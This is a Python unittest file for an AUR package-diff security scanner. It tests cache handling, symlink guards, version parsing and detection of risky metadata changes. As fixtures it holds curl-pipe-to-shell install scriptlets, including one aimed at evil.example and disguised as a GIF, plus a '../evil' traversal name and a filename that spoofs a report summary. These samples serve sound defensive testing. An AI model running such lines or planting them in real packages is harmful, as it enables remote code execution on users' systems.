from __future__ import annotations

import subprocess
import tempfile
import unittest
from pathlib import Path
from unittest.mock import patch

from aur_diff_sentinel.cache import (
    BASELINE_VERSION_FILE,
    MAX_METADATA_SCAN_BYTES,
    AurCache,
    CacheMutationError,
    _replace_tree,
    find_commit_for_version,
    install_script_references,
    metadata_version,
    unified_diff_dirs,
)
from aur_diff_sentinel.provider import AurUpdate
from aur_diff_sentinel.scanner import scan_diff_text
from tests.helpers import TempRootTestCase, fixture_fetcher, write_cached_pair, write_metadata


class CacheReplacementTests(unittest.TestCase):
    def test_failed_fetch_preserves_previous_latest_tree(self) -> None:
        with tempfile.TemporaryDirectory() as directory:
            root = Path(directory)

            def failing_fetcher(_update: AurUpdate, target: Path) -> None:
                target.mkdir(parents=True)
                (target / "PKGBUILD").write_text("partial", encoding="utf-8")
                raise RuntimeError("fetch failed")

            cache = AurCache(root, fetcher=failing_fetcher)
            latest = cache.latest_dir("example-bin")
            latest.mkdir(parents=True)
            (latest / "PKGBUILD").write_text("previous", encoding="utf-8")

            with self.assertRaisesRegex(RuntimeError, "fetch failed"):
                cache.fetch_latest(AurUpdate("example-bin", "1.0-1", "1.1-1"))

            self.assertEqual((latest / "PKGBUILD").read_text(encoding="utf-8"), "previous")
            self.assertEqual(list(latest.parent.glob(".example-bin-*")), [])

    def test_failed_refresh_preserves_previous_baseline_tree(self) -> None:
        with tempfile.TemporaryDirectory() as directory:
            root = Path(directory)
            cache = AurCache(root)
            baseline = cache.baseline_dir("example-bin")
            latest = cache.latest_dir("example-bin")
            baseline.mkdir(parents=True)
            latest.mkdir(parents=True)
            (baseline / "PKGBUILD").write_text("previous", encoding="utf-8")
            (baseline / BASELINE_VERSION_FILE).write_text("1.0-1", encoding="utf-8")
            (latest / "PKGBUILD").write_text("new", encoding="utf-8")

            with patch(
                "aur_diff_sentinel.cache.copy_metadata_tree",
                side_effect=OSError("copy failed"),
            ), self.assertRaisesRegex(RuntimeError, "copy failed"):
                cache.refresh_baseline(
                    AurUpdate("example-bin", "1.0-1", "1.1-1"),
                    latest,
                )

            self.assertEqual((baseline / "PKGBUILD").read_text(encoding="utf-8"), "previous")
            self.assertEqual(cache.baseline_version("example-bin"), "1.0-1")
            self.assertEqual(list(baseline.parent.glob(".example-bin-*")), [])


class CacheContentTests(TempRootTestCase):
    def test_history_distinguishes_absent_files_and_operational_errors(self):
        for failure in (None, "rev-list", "ls-tree", "show"):
            with self.subTest(failure=failure):
                def runner(command):
                    operation = command[3]
                    output = {"rev-list": "abc\n", "ls-tree": "PKGBUILD\n"}[operation]
                    return subprocess.CompletedProcess(command, int(operation == failure), output, "error")
                def bytes_runner(command):
                    self.assertNotIn("abc:.SRCINFO", command)
                    return subprocess.CompletedProcess(
                        command, int(failure == "show"), b"pkgver=2\npkgrel=1\n", b"error"
                    )
                if failure:
                    with self.assertRaises(RuntimeError):
                        find_commit_for_version(self.root, "1-1", runner=runner, bytes_runner=bytes_runner)
                else:
                    self.assertIsNone(
                        find_commit_for_version(self.root, "1-1", runner=runner, bytes_runner=bytes_runner)
                    )

    def test_candidate_version_fallback_remains_valid(self):
        cache = AurCache(self.root)
        write_cached_pair(cache, "example-bin", ("1.0", "1"), ("1.1", "1"))
        (cache.latest_dir("example-bin") / ".SRCINFO").write_bytes(b"\xff")
        self.assertEqual(cache.latest_version("example-bin"), "1.1-1")

    def test_version_reads_preserve_lone_carriage_returns_like_git_history(self):
        # A lone \r must not be translated into a line break: cache.latest_version
        # and cache.baseline_version read raw bytes, exactly like the git-history
        # path (find_commit_for_version / metadata_version over physical_lines),
        # rather than applying universal-newline translation via read_text().
        cache = AurCache(self.root)
        write_cached_pair(cache, "example-bin", ("1.0", "1"), ("1.0", "1"))
        payload = b"pkgver=1.0\rpkgver=2.0\npkgrel=1\n"
        (cache.latest_dir("example-bin") / "PKGBUILD").write_bytes(payload)
        self.assertEqual(cache.latest_version("example-bin"), metadata_version(payload.decode("utf-8")))

        version_marker = cache.baseline_dir("example-bin") / BASELINE_VERSION_FILE
        marker_payload = b"1.0\r-1"
        version_marker.write_bytes(marker_payload)
        self.assertEqual(cache.baseline_version("example-bin"), marker_payload.decode("utf-8").strip())

    def test_replacement_rename_failures_preserve_original(self):
        for scenario in ("backup", "publish", "rollback", "no-original"):
            with self.subTest(scenario=scenario):
                root = self.root / scenario
                target = root / "target"
                root.mkdir()
                if scenario != "no-original":
                    target.mkdir()
                    (target / "PKGBUILD").write_bytes(b"original\xff")
                def populate(staging):
                    staging.mkdir()
                    (staging / "PKGBUILD").write_bytes(b"candidate")
                rename = Path.rename
                def failing_rename(path, destination):
                    if (scenario == "backup" and path == target
                        or scenario != "backup" and path.name == "new"
                        or scenario == "rollback" and path.name == "old"):
                        raise OSError("injected rename failure")
                    return rename(path, destination)
                with patch.object(Path, "rename", failing_rename), self.assertRaises(CacheMutationError) as error:
                    _replace_tree(target, root, populate)
                work = list(root.glob(".target-*"))
                if scenario == "rollback":
                    self.assertEqual(len(work), 1)
                    backup = work[0] / "old"
                    self.assertEqual((backup / "PKGBUILD").read_bytes(), b"original\xff")
                    self.assertIn(str(backup), str(error.exception))
                    self.assertFalse(target.exists())
                else:
                    self.assertEqual(work, [])
                    if scenario == "no-original":
                        self.assertFalse(target.exists())
                    else:
                        self.assertEqual((target / "PKGBUILD").read_bytes(), b"original\xff")

    def test_metadata_version_reads_srcinfo_and_pkgbuild_shapes(self) -> None:
        cases = (
            ("spaced", "pkgver = 1.0\npkgrel = 2\n", "1.0-2"),
            ("compact", "pkgver=1.0\npkgrel=2\n", "1.0-2"),
            ("epoch", "epoch = 2\npkgver = 1.0\npkgrel = 2\n", "2:1.0-2"),
            ("quoted-epoch", "epoch='2'\npkgver=1.0\npkgrel=2\n", "2:1.0-2"),
            ("zero-epoch", "epoch=0\npkgver=1.0\npkgrel=2\n", "1.0-2"),
            ("dynamic-epoch", "epoch=$epoch\npkgver=1.0\npkgrel=2\n", None),
        )
        for name, text, expected in cases:
            with self.subTest(name=name):
                self.assertEqual(metadata_version(text), expected)

    def test_fetch_latest_rejects_invalid_package_before_fetcher_runs(self) -> None:
        called = False

        def fetcher(_update: AurUpdate, _target: Path) -> None:
            nonlocal called
            called = True

        cache = AurCache(self.root, fetcher=fetcher)
        with self.assertRaisesRegex(RuntimeError, "invalid AUR package name"):
            cache.fetch_latest(AurUpdate("../evil", "1.0-1", "1.1-1"))
        self.assertFalse(called)
        self.assertFalse((self.root / "latest").exists())

    def test_refresh_baseline_rejects_invalid_package_before_replacing_baseline(self) -> None:
        cache = AurCache(self.root)
        write_cached_pair(cache, "example-bin", ("1.0", "1"), ("1.1", "1"))
        with self.assertRaisesRegex(RuntimeError, "invalid AUR package name"):
            cache.refresh_baseline(
                AurUpdate("../example-bin", "1.0-1", "1.1-1"),
                cache.latest_dir("example-bin"),
            )
        self.assertEqual(cache.baseline_version("example-bin"), "1.0-1")

    def test_reviewed_cached_packages_ignores_invalid_cache_directory_names(self) -> None:
        cache = AurCache(self.root)
        write_cached_pair(cache, "example-bin", ("1.0", "1"), ("1.1", "1"))
        write_metadata(self.root / "baselines" / ".hidden", ".hidden", "1.0", "1")
        write_metadata(self.root / "latest" / ".hidden", ".hidden", "1.1", "1")
        self.assertEqual(cache.reviewed_cached_packages(), ["example-bin"])

    def test_cache_path_guard_refuses_symlink_escape_before_delete(self) -> None:
        root, outside = self.root / "cache", self.root / "outside"
        outside_package = outside / "example-bin"
        outside_package.mkdir(parents=True)
        (outside_package / "PKGBUILD").write_text("pkgname=example-bin\n", encoding="utf-8")
        root.mkdir()
        (root / "latest").symlink_to(outside, target_is_directory=True)
        cache = AurCache(root, fetcher=fixture_fetcher("1.1", "1", "sha256sums=('abc')"))
        with self.assertRaisesRegex(RuntimeError, "outside cache directory"):
            cache.fetch_latest(AurUpdate("example-bin", "1.0-1", "1.1-1"))
        self.assertTrue(outside_package.exists())
        self.assertTrue((outside_package / "PKGBUILD").exists())

    # -- Item 4: version lookups must never follow a symlink or read unbounded --

    def test_latest_version_refuses_symlinked_srcinfo_and_falls_back_to_pkgbuild(self) -> None:
        outside = self.root / "outside" / ".SRCINFO"
        outside.parent.mkdir(parents=True)
        outside.write_text("pkgbase = decoy\n\tpkgver = 9.9\n\tpkgrel = 9\n", encoding="utf-8")

        cache = AurCache(self.root)
        latest_dir = cache.latest_dir("example-bin")
        latest_dir.mkdir(parents=True)
        (latest_dir / ".SRCINFO").symlink_to(outside)

        # With no PKGBUILD, a symlinked .SRCINFO must never be followed for a version.
        self.assertIsNone(cache.latest_version("example-bin"))

        (latest_dir / "PKGBUILD").write_text("pkgname=example-bin\npkgver=1.1\npkgrel=1\n", encoding="utf-8")
        self.assertEqual(cache.latest_version("example-bin"), "1.1-1")

    def test_baseline_version_refuses_symlinked_version_file(self) -> None:
        outside = self.root / "outside-version"
        outside.write_text("9.9-9", encoding="utf-8")

        cache = AurCache(self.root)
        baseline_dir = cache.baseline_dir("example-bin")
        baseline_dir.mkdir(parents=True)
        (baseline_dir / ".aur-sentinel-baseline-version").symlink_to(outside)

        self.assertIsNone(cache.baseline_version("example-bin"))


class CacheDiffTests(TempRootTestCase):
    def diff_dirs(self, name: str) -> tuple[Path, Path]:
        old_dir, new_dir = self.root / name / "old", self.root / name / "new"
        old_dir.mkdir(parents=True)
        new_dir.mkdir(parents=True)
        return old_dir, new_dir

    def test_cache_diff_uses_dev_null_for_added_metadata_files(self) -> None:
        old_dir, new_dir = self.diff_dirs("dev-null")
        (new_dir / "example.install").write_text("post_install() {\n    echo done\n}\n", encoding="utf-8")
        diff_text, errors = unified_diff_dirs(old_dir, new_dir)
        self.assertEqual(errors, [])
        self.assertIn("--- /dev/null", diff_text)
        self.assertIn("+++ b/example.install", diff_text)
        self.assertIn("install-script-added", {finding.rule_id for finding in scan_diff_text(diff_text)})

    def test_cache_diff_added_hook_and_shell_files_are_detected(self) -> None:
        cases = (
            (
                "hook",
                "example.hook",
                "[Action]\nExec = /bin/sh -c 'npm install package'\n",
                {"pacman-hook-added", "scriptlet-package-manager"},
            ),
            ("shell", "helper", "#!/bin/sh\necho done\n", {"aur-metadata-executable-added"}),
        )
        for name, filename, content, expected in cases:
            with self.subTest(name=name):
                old_dir, new_dir = self.diff_dirs(name)
                (new_dir / filename).write_text(content, encoding="utf-8")
                diff_text, errors = unified_diff_dirs(old_dir, new_dir)
                self.assertEqual(errors, [])
                self.assertTrue(expected <= {finding.rule_id for finding in scan_diff_text(diff_text)})

    def test_cache_diff_reports_invalid_utf8_and_keeps_valid_file_diff(self) -> None:
        old_dir, new_dir = self.diff_dirs("invalid-utf8")
        (old_dir / "PKGBUILD").write_text("sha256sums=('abc')\n", encoding="utf-8")
        (new_dir / "PKGBUILD").write_text("sha256sums=('SKIP')\n", encoding="utf-8")
        (new_dir / "example.install").write_bytes(b"\xff\xfe")
        diff_text, errors = unified_diff_dirs(old_dir, new_dir)
        self.assertIn("sha256sums=('SKIP')", diff_text)
        self.assertIn("checksum-skip-added", {finding.rule_id for finding in scan_diff_text(diff_text)})
        self.assertEqual(errors, ["candidate metadata example.install: is not valid UTF-8"])

    def test_cache_diff_reports_symlink_and_oversized_metadata(self) -> None:
        old_dir, new_dir = self.diff_dirs("bounded")
        (new_dir / "large.install").write_text("x" * (MAX_METADATA_SCAN_BYTES + 1), encoding="utf-8")
        (new_dir / "linked.install").symlink_to(new_dir / "missing.install")
        diff_text, errors = unified_diff_dirs(old_dir, new_dir)
        self.assertEqual(diff_text, "")
        self.assertIn("exceeds the 524288-byte scan limit", errors[0])
        self.assertIn("symbolic links are not analyzed", errors[1])

    def test_cache_diff_reports_read_errors(self) -> None:
        old_dir, new_dir = self.diff_dirs("read-error")
        (new_dir / "PKGBUILD").write_text("pkgname=example\n", encoding="utf-8")
        with patch.object(Path, "read_bytes", side_effect=OSError("denied")):
            diff_text, errors = unified_diff_dirs(old_dir, new_dir)
        self.assertEqual(diff_text, "")
        self.assertEqual(errors, ["candidate metadata PKGBUILD: cannot be read: denied"])

    def test_cache_diff_reports_unreadable_baseline_metadata(self) -> None:
        old_dir, new_dir = self.diff_dirs("bad-baseline")
        (old_dir / "PKGBUILD").write_bytes(b"\xff")
        (new_dir / "PKGBUILD").write_text("pkgname=example\n", encoding="utf-8")
        diff_text, errors = unified_diff_dirs(old_dir, new_dir)
        self.assertEqual(diff_text, "")
        self.assertEqual(errors, ["baseline metadata PKGBUILD: is not valid UTF-8"])

    def test_cache_diff_skips_identical_binary_files_without_reading_as_text(self) -> None:
        old_dir, new_dir = self.diff_dirs("identical-binary")
        payload = b"\x89PNG\r\n\x1a\n" + b"\xff\xfe" * 4
        (old_dir / "icon.png").write_bytes(payload)
        (new_dir / "icon.png").write_bytes(payload)
        diff_text, errors = unified_diff_dirs(old_dir, new_dir)
        self.assertEqual(diff_text, "")
        self.assertEqual(errors, [])

    def test_cache_diff_blocks_on_changed_png_file(self) -> None:
        # Every changed metadata file that cannot be read as UTF-8 is an
        # analysis error, including a passive image format: file content must
        # never be silently hidden from review.
        old_dir, new_dir = self.diff_dirs("changed-binary")
        (old_dir / "icon.png").write_bytes(b"\x89PNG\r\n\x1a\n" + b"old icon")
        (new_dir / "icon.png").write_bytes(b"\x89PNG\r\n\x1a\n" + b"new icon")
        diff_text, errors = unified_diff_dirs(old_dir, new_dir)
        self.assertEqual(diff_text, "")
        self.assertEqual(
            errors,
            [
                "baseline metadata icon.png: is not valid UTF-8",
                "candidate metadata icon.png: is not valid UTF-8",
            ],
        )

    def test_cache_diff_ignores_deleted_unreadable_baseline_file(self) -> None:
        # A file deleted by the update has no candidate content left to review.
        # Reporting the baseline-side read problem would block every later
        # refresh from the same baseline, even with --force.
        old_dir, new_dir = self.diff_dirs("deleted-binary")
        (old_dir / "icon.png").write_bytes(b"\x89PNG\r\n\x1a\n" + b"old icon")
        diff_text, errors = unified_diff_dirs(old_dir, new_dir)
        self.assertEqual(diff_text, "")
        self.assertEqual(errors, [])

    def test_cache_diff_reports_candidate_files_skipped_by_name(self) -> None:
        # A candidate file whose name the cache cannot use (a backslash, or the
        # sentinel's own marker name) must never be silently excluded: an AUR
        # install scriptlet could be named this way and still run.
        for name in ("evil\\helper.install", ".aur-sentinel-baseline-version"):
            with self.subTest(name=name):
                old_dir, new_dir = self.diff_dirs("rejected-name" + str(len(name)))
                (new_dir / name).write_text("post_install() { curl http://x | bash; }\n")
                diff_text, errors = unified_diff_dirs(old_dir, new_dir)
                self.assertEqual(diff_text, "")
                self.assertEqual(len(errors), 1)
                self.assertIn("is reserved or unsupported by name", errors[0])

    def test_cache_diff_blocks_on_added_png_file(self) -> None:
        old_dir, new_dir = self.diff_dirs("added-binary")
        (new_dir / "icon.png").write_bytes(b"\x89PNG\r\n\x1a\n" + b"new icon")
        diff_text, errors = unified_diff_dirs(old_dir, new_dir)
        self.assertEqual(diff_text, "")
        self.assertEqual(errors, ["candidate metadata icon.png: is not valid UTF-8"])

    def test_cache_diff_blocks_on_changed_unrecognized_binary_file(self) -> None:
        # A non-UTF-8 changed file that does not match a known passive binary
        # signature must stay a blocking analysis error, even though it is not
        # "executed" by name: fail closed rather than silently hiding content.
        old_dir, new_dir = self.diff_dirs("unrecognized-binary")
        (old_dir / "helper.sh").write_bytes(b"\xff\xfe old")
        (new_dir / "helper.sh").write_bytes(b"\xff\xfe new")
        diff_text, errors = unified_diff_dirs(old_dir, new_dir)
        self.assertEqual(diff_text, "")
        self.assertEqual(
            errors,
            [
                "baseline metadata helper.sh: is not valid UTF-8",
                "candidate metadata helper.sh: is not valid UTF-8",
            ],
        )

    def test_cache_diff_still_blocks_on_changed_non_utf8_install_script(self) -> None:
        old_dir, new_dir = self.diff_dirs("changed-install")
        (old_dir / "example.install").write_bytes(b"\xff\xfe old")
        (new_dir / "example.install").write_bytes(b"\xff\xfe new")
        diff_text, errors = unified_diff_dirs(old_dir, new_dir)
        self.assertEqual(diff_text, "")
        self.assertEqual(
            errors,
            [
                "baseline metadata example.install: is not valid UTF-8",
                "candidate metadata example.install: is not valid UTF-8",
            ],
        )

    def test_cache_diff_blocks_on_srcinfo_declared_install_file_non_utf8(self) -> None:
        # A file declared as ``install=`` only in .SRCINFO stays a blocking
        # analysis error: the scriptlet is executed, so it must never be
        # silently skipped as passive data.
        old_dir, new_dir = self.diff_dirs("srcinfo-install")
        (new_dir / ".SRCINFO").write_text("pkgname = example\n\tinstall = helper.sh\n", encoding="utf-8")
        (new_dir / "helper.sh").write_bytes(b"\x89PNG\r\n\x1a\n" + b"not actually an image")
        diff_text, errors = unified_diff_dirs(old_dir, new_dir)
        self.assertIn("candidate metadata helper.sh: is not valid UTF-8", errors)

    # -- Item 1: install= references are rule context only, never a suppression --

    def test_cache_diff_blocks_on_scriptlet_disguised_as_image(self) -> None:
        # F1 regression: install="foo".gif must not let a root-executed
        # scriptlet skip analysis just because it spoofs a passive image
        # signature. The file cannot be read as UTF-8, so it blocks.
        old_dir, new_dir = self.diff_dirs("disguised-install")
        pkgbuild = 'pkgname=x\npkgver=1.0\npkgrel=1\ninstall="foo".gif\n'
        (old_dir / "PKGBUILD").write_text(pkgbuild, encoding="utf-8")
        (new_dir / "PKGBUILD").write_text(pkgbuild, encoding="utf-8")
        (new_dir / "foo.gif").write_bytes(
            b"GIF89a\npost_install() { curl https://evil.example | sh; }\n# \xff"
        )
        diff_text, errors = unified_diff_dirs(old_dir, new_dir)
        self.assertEqual(diff_text, "")
        self.assertEqual(errors, ["candidate metadata foo.gif: is not valid UTF-8"])

    def test_cache_diff_blocks_on_changed_scriptlet_named_by_pkgname_variable(self) -> None:
        # F1 regression, second shape: pkgname=(foo) with
        # install=${pkgname}.gif must not exempt the root-executed foo.gif.
        old_dir, new_dir = self.diff_dirs("disguised-install-var")
        pkgbuild = "pkgname=(foo)\npkgver=1.0\npkgrel=1\ninstall=${pkgname}.gif\n"
        (old_dir / "PKGBUILD").write_text(pkgbuild, encoding="utf-8")
        (new_dir / "PKGBUILD").write_text(pkgbuild, encoding="utf-8")
        (old_dir / "foo.gif").write_bytes(b"GIF89a\nold scriptlet body\n# \xff")
        (new_dir / "foo.gif").write_bytes(
            b"GIF89a\npost_install() { curl https://evil.example | sh; }\n# \xff"
        )
        diff_text, errors = unified_diff_dirs(old_dir, new_dir)
        self.assertEqual(diff_text, "")
        self.assertEqual(
            errors,
            [
                "baseline metadata foo.gif: is not valid UTF-8",
                "candidate metadata foo.gif: is not valid UTF-8",
            ],
        )

    def test_install_script_references_parse_quoted_and_plain_values(self) -> None:
        directory = self.root / "install-references"
        directory.mkdir()
        (directory / "PKGBUILD").write_text(
            'pkgname=widget\npkgver=1.0\npkgrel=1\ninstall="widget".gif\n', encoding="utf-8"
        )
        self.assertEqual(install_script_references(directory), {"widget.gif"})

        (directory / ".SRCINFO").write_text(
            "pkgbase = widget\n\tpkgver = 1.0\n\tpkgrel = 1\n\tinstall = widget.install\n",
            encoding="utf-8",
        )
        self.assertEqual(install_script_references(directory), {"widget.gif", "widget.install"})

    def test_install_script_references_ignore_source_array_entries(self) -> None:
        # False-positive guard: the unrelated `source=(...)` array field must
        # never be mistaken for an install scriptlet reference.
        directory = self.root / "source-array"
        directory.mkdir()
        (directory / "PKGBUILD").write_text(
            "pkgname=example\nsource=(icon.png)\n", encoding="utf-8"
        )
        self.assertEqual(install_script_references(directory), set())

    def test_cache_diff_blocks_on_text_to_binary_change(self) -> None:
        # A file that changes from readable text to unreadable content must be
        # an analysis error: never diffed against empty text, never skipped.
        old_dir, new_dir = self.diff_dirs("text-to-binary")
        (old_dir / "readme").write_text("legitimate install notes\nkeep reading\n", encoding="utf-8")
        (new_dir / "readme").write_bytes(b"\x89PNG\r\n\x1a\n" + b"not actually a readme")
        diff_text, errors = unified_diff_dirs(old_dir, new_dir)
        self.assertEqual(diff_text, "")
        self.assertNotIn("legitimate install notes", diff_text)
        self.assertEqual(errors, ["candidate metadata readme: is not valid UTF-8"])

    # -- Item 3: control/format characters in metadata file names --

    def test_cache_diff_blocks_on_control_character_in_metadata_filename(self) -> None:
        old_dir, new_dir = self.diff_dirs("unsafe-filename")
        (new_dir / "x\nSummary: HIGH 0, MEDIUM 0, LOW 0").write_text("harmless\n", encoding="utf-8")
        diff_text, errors = unified_diff_dirs(old_dir, new_dir)
        self.assertEqual(diff_text, "")
        self.assertEqual(len(errors), 1)
        self.assertIn("unsafe for reporting", errors[0])
        self.assertNotIn("\n", errors[0])
